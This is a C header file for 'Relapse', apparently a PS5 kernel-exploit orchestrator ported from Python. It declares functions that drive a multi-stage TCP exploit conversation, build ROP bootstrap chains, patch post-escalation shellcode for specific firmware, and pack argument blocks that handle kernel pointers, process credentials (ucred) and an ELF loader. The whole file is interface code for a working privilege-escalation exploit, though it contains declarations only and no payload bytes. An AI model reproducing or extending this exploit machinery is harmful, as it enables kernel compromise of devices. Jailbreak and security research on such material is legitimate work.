/* Relapse kernel-exploit orchestrator. Port of chains/relapse.py.
 *
 * The stage ROP builders live in bp_relapse_stages.{c,h} (verified byte-for-byte
 * against Python). This file drives the multi-stage TCP conversation through a
 * transport callback, so the pure chain/struct builders below are host-testable
 * and the interactive run() is exercised on-device. */
#pragma once
#include "bp_rop.h"
#include "bp_relapse_stages.h"

/* Transport the orchestrator talks through (TCP pivot connection on device,
 * or a mock in the host harness). send/recv_exact return bytes transferred,
 * <0 on error. delay_ms may be NULL (skipped); it gives the PS5 time to post a
 * recvfrom before the host streams bulk payload bytes. */
typedef struct {
    int  (*send)(void *ctx, const uint8_t *buf, size_t len);
    int  (*recv_exact)(void *ctx, uint8_t *buf, size_t len, int timeout_ms);
    void (*delay_ms)(void *ctx, int ms);
    void *ctx;
} bp_transport;

typedef struct {
    bp_fw_t          fw;
    bp_transport     t;
    uint64_t         N, LC, LK_base, kbase;
    uint64_t         payload_dest;   /* where stage chains are reloaded (BUF+0x40000+0x50) */
    const uint8_t   *kexp;    size_t kexp_len;
    const uint8_t   *elfldr;  size_t elfldr_len;
    const uint8_t   *post_esc;        size_t post_esc_len;
    const uint8_t   *post_repair;     size_t post_repair_len;
} bp_relapse_ctx;

/* Run the full relapse chain over the transport. Returns 0 on success, -1 on
 * failure (a best-effort stage_done(halt) is sent first). */
int bp_relapse_run(bp_relapse_ctx *c);

/* ── Deterministic builders (host-parity tested in host_test/) ────────── */

/* build_chain_relapse(): bootstrap chain that establishes the CHAIN_B reload
 * loop. Writes the built bytes into out (cap bytes); returns length, 0 on error. */
size_t bp_relapse_bootstrap_chain(const bp_fw_t *f, uint64_t N, uint64_t LC,
                                  uint64_t LK_base, uint64_t base,
                                  uint8_t *out, size_t cap);

/* _pack_post_return_repair_args(): flat 88-byte arg block for the crossed-pipe
 * ShellCore-segment repair shellcode. fds = {master_rd, master_wr, victim_rd,
 * victim_wr}. Writes 88 bytes to out. */
#define BP_REPAIR_ARGS_LEN 88u
void bp_relapse_pack_repair_args(uint64_t read_ptr, uint64_t write_ptr,
                                 const int32_t fds[4],
                                 uint64_t seg_addr_field, uint64_t orig_addr,
                                 uint64_t seg_size_field, uint64_t orig_size,
                                 uint8_t out[BP_REPAIR_ARGS_LEN]);

/* _patch_post_esc(): translate post_esc.bin's baked-in 13.20 mcpy-relative
 * displacements for firmware f. Copies in[n] to out[n] then patches in place.
 * Returns 0 on success, -1 if any displacement is not found exactly once. */
int bp_relapse_patch_post_esc(const bp_fw_t *f, const uint8_t *in, size_t n,
                              uint8_t *out);

/* Inputs to the post-escalation "mega2" shellcode argument block. All the
 * runtime-read kernel values the orchestrator gathers before launch. */
typedef struct {
    uint64_t N, LC, LK_base, kbase;
    uint64_t fd_ptr, found_proc, ucred, allproc_addr;
    uint64_t oid_c_kind_addr, oid_c_arg1_addr, oid_b_kind, oid_b_arg1,
             oid_a_kind, oid_a_arg1;
    uint32_t saved_oid_a_arg1[2], saved_oid_b_arg1[2], saved_oid_c_arg1[2];
    int32_t  mib_cpus[4], mib_maxcpus[4], mib_oidc[4];
    int      mib_oidc_len;
    uint64_t kexp_staging, elfldr_staging;
    uint32_t kexp_size, elfldr_size;
    const uint32_t *orig_ucred;              /* 13 saved u32 */
    const uint32_t *cleanup_ids; int cleanup_n;
    const uint32_t *valid_aio_fds; int aio_fds_n;
} bp_mega2_in;

/* _run_exploit()'s mega2 arg packer. Writes into out (cap bytes); returns the
 * total length (incl. the trailing 0x38 output struct), 0 on overflow. */
size_t bp_relapse_pack_mega2_args(const bp_fw_t *f, const bp_mega2_in *in,
                                  uint8_t *out, size_t cap);
